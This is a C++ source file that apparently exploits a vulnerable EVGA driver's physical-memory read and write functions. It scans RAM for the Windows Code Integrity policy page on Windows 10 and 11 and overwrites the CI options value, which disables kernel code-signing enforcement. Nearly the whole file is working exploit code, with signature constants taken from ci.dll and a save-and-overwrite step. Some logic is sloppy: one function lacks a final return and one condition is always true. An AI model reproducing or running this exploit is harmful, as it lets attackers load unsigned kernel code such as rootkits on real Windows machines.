#include <windows.h>
#include <iostream>

#pragma warning( disable: 4477 )

#include "WMI.h" 
#include "EVGA.h" 
#include "PhysMem.h" 
#include "WinVer.h" 

DWORD64 GetHighestPhysicalAddress()
{
	typedef NTSTATUS ( NTAPI* NtQuerySystemInformation_ ) ( INT Class, PVOID pSystemInformation, ULONG SystemInformationLength, PULONG pReturnLength );
	NtQuerySystemInformation_ pNtQuerySystemInformation = (NtQuerySystemInformation_)GetProcAddress( GetModuleHandle( L"ntdll.dll" ), "NtQuerySystemInformation" ); 

	typedef struct
	{
		DWORD64 TotalPhysicalBytes;
		DWORD64 LowestPhysicalAddress;
		DWORD64 HighestPhysicalAddress; 

	}SYSTEM_PHYSICAL_MEMORY_INFORMATION, *PSYSTEM_PHYSICAL_MEMORY_INFORMATION; 

	SYSTEM_PHYSICAL_MEMORY_INFORMATION PhysInfo = {0}; 

	DWORD dwRet = 0; 
	if(pNtQuerySystemInformation( 0xB8, (PVOID)&PhysInfo, sizeof(SYSTEM_PHYSICAL_MEMORY_INFORMATION), &dwRet ) != 0) 
	{
		//printf( "Cannot get Highest Physical Address!!\n" ); 
		//getchar();
		return 0; 
	}

	//printf( "PhysMemInfo:\n\tLowest: %p\n\tHighest: %p\n\tTotal: %p\n", PhysInfo.LowestPhysicalAddress, PhysInfo.HighestPhysicalAddress, PhysInfo.TotalPhysicalBytes ); 

	return PhysInfo.HighestPhysicalAddress; 
}

DWORD_PTR GetSIPolicyValue()
{
	return 0x23800000020;
}

BOOL VerifyCIPolicyPageWin10( HANDLE hDevice, DWORD_PTR dwTarget ) //Desperate attemp tbh....
{
	for(DWORD_PTR dwPhysical = (dwTarget + 0x8); dwPhysical < (dwTarget + 0x28); dwPhysical += 0x8)
	{
		DWORD dwSize = 0;
		DWORD_PTR dwData = 0; 
		if(ReadPhysicalMemory( hDevice, (PVOID)dwPhysical, (PBYTE)&dwData, 0x8, &dwSize ) ) //win11 = 0x838DD3004 win10 = 0x461B1D0
		{
			if(dwData != 0x0)
				return FALSE; 
		}
	}

	return TRUE; 
}

BOOL ExploitWin10( HANDLE hDevice )
{
	//printf( "1\n"); 

	DWORD_PTR dwSIPolicy = GetSIPolicyValue(); 

	DWORD_PTR dwHighestPhysicalAddress = GetHighestPhysicalAddress();
	//printf( "2\n"); 

	DWORD_PTR dwData = 0; 
	for(DWORD_PTR dwPhysical = 0x100000; dwPhysical < dwHighestPhysicalAddress; dwPhysical += 0x8)
	{
		if(IsInUnavailablePhysicalRange( dwPhysical ) )
			continue; 

		//printf( "3\n"); 

		if(ReadPhysicalMemory( hDevice, (PVOID)dwPhysical, (PBYTE)&dwData, 0x8, &dwSize ) ) //win11 = 0x838DD3004 win10 = 0x461B1D0
		{
			static DWORD dwLog = 0; 

			if(dwLog > 0x1000) //no need to log every damn address, slows it down too much?
			{
				dwLog = 0;
				//printf( "dwPhysical: %p\n", dwPhysical ); 
			}

			dwLog += 0x8; 

			if(dwData == dwSIPolicy) //Some value that's always the same. Verified in ci.dll
			{
				//printf( "dwData: %p\n", dwData );

				for(dwCIOptions_Win10 = dwPhysical; dwCIOptions_Win10 < (dwPhysical + 0x300); dwCIOptions_Win10 += 0x8)
				{
					dwSize = 0;
					if(ReadPhysicalMemory( hDevice, (PVOID)(dwCIOptions_Win10), (PBYTE)&dwData, 0x8, &dwSize ) )
					{
						DWORD dwHigh = (DWORD)((dwData >> 32) & 0xFFFFFFFF);
						DWORD dwLow = (DWORD)((dwData) & 0xFFFFFFFF);

						if(dwHigh == 0 && ( (dwLow & 0x6) && dwLow < 0x1000000) )
						{
							if(VerifyCIPolicyPageWin10( hDevice, dwPhysical ) )
							{
								//printf( "Data: %p\n", dwData ); 
								ReadPhysicalMemory(hDevice, (PVOID)dwCIOptions_Win10, (PBYTE)&dwRestore, 0x8, &dwSize);

								dwSize = 0; 
								BOOL bWrite = WritePhysicalMemory( hDevice, (PVOID)(dwCIOptions_Win10), (PBYTE)&dwWrite, 0x8, &dwSize );

								//printf( "bWrite: %d\n", bWrite );

								//getchar(); 
						
								return bWrite;
							}
						}
					}
				}
			}
		}
	}
}

BOOL VerifyCIPolicyPageWin11( HANDLE hDevice, DWORD_PTR dwTarget ) //Desperate attemp tbh....
{
	for(DWORD_PTR dwPhysical = (dwTarget + 0x28); dwPhysical < (dwTarget + 0x500); dwPhysical += 0x8)
	{
		DWORD dwSize = 0;
		DWORD_PTR dwData = 0; 
		if(ReadPhysicalMemory( hDevice, (PVOID)dwPhysical, (PBYTE)&dwData, 0x8, &dwSize ) ) //win11 = 0x838DD3004 win10 = 0x461B1D0
		{
			if(dwData != 0x0) //the rest of that page should just be 0! Thanks for putting into a separate page MS!
				return FALSE; 
		}
	}

	return TRUE; 
}

BOOL ExploitWin11( HANDLE hDevice )
{
	DWORD_PTR dwHighestPhysicalAddress = GetHighestPhysicalAddress(); 

	 //+0x1000 because I only need to read the first bytes of a page in physical memory, the CI Options are in a specific page ( CIPolicy ) -> verified to work like this on win11 22h2/23h2/24h2
	DWORD_PTR dwData = 0; 
	for(dwPhysical_Win11 = 0x100000000; dwPhysical_Win11 < 0x1000000000; dwPhysical_Win11 += 0x1000)
	{
		if(IsInUnavailablePhysicalRange( dwPhysical_Win11 ) )
			continue; 

		static DWORD dwLog = 0; 

		if(dwLog > 0x1000)
		{
			dwLog = 0;
			//printf( "dwPhysical_Win11: %p\n", dwPhysical_Win11 ); 
		}

		dwLog += 0x8; 

		if(ReadPhysicalMemory( hDevice, (PVOID)dwPhysical_Win11, (PBYTE)&dwData, 0x8, &dwSize ) ) //win11 = 0x838DD3004 win10 = 0x461B1D0
		{
			DWORD dwHigh = (DWORD)((dwData >> 32) & 0xFFFFFFFF);
			DWORD dwLow = (DWORD)((dwData) & 0xFFFFFFFF);

			DWORD64 dwDataPtrs[3] = {0}; 
			dwDataPtrs[0] = dwData; 

			if(dwHigh <= 0x1000000 && dwHigh > 0 && dwLow == 0x0)
			{
				dwSize = 0;
				if(ReadPhysicalMemory( hDevice, (PVOID)(dwPhysical_Win11 + 0x8), (PBYTE)&dwData, 0x8, &dwSize ) )
				{
					dwDataPtrs[1] = dwData; 

					if(dwData == 0x800400000000) //Some value that's always the same. Verified in ci.dll
					{
						dwSize = 0;
						if(ReadPhysicalMemory( hDevice, (PVOID)(dwPhysical_Win11 + 0x10), (PBYTE)&dwData, 0x8, &dwSize ) )
						{
							dwDataPtrs[2] = dwData; 

							if(dwData >= 0x0 || dwData <= 0x0FFF/*max options*/) //developer options?
							{
								if(VerifyCIPolicyPageWin11( hDevice, dwPhysical_Win11 ) )
								{

									ReadPhysicalMemory(hDevice, (PVOID)dwPhysical_Win11, (PBYTE)&dwRestore, 0x8, &dwSize);

									dwSize = 0; 
									BOOL bWrite = WritePhysicalMemory( hDevice, (PVOID)(dwPhysical_Win11), (PBYTE)&dwWrite, 0x8, &dwSize );

									//printf( "bWrite: %d\n", bWrite );
								
									//getchar(); 
									return bWrite;
								}
							}
						}
					}
				}
			}
		}
	}
	return FALSE;
}
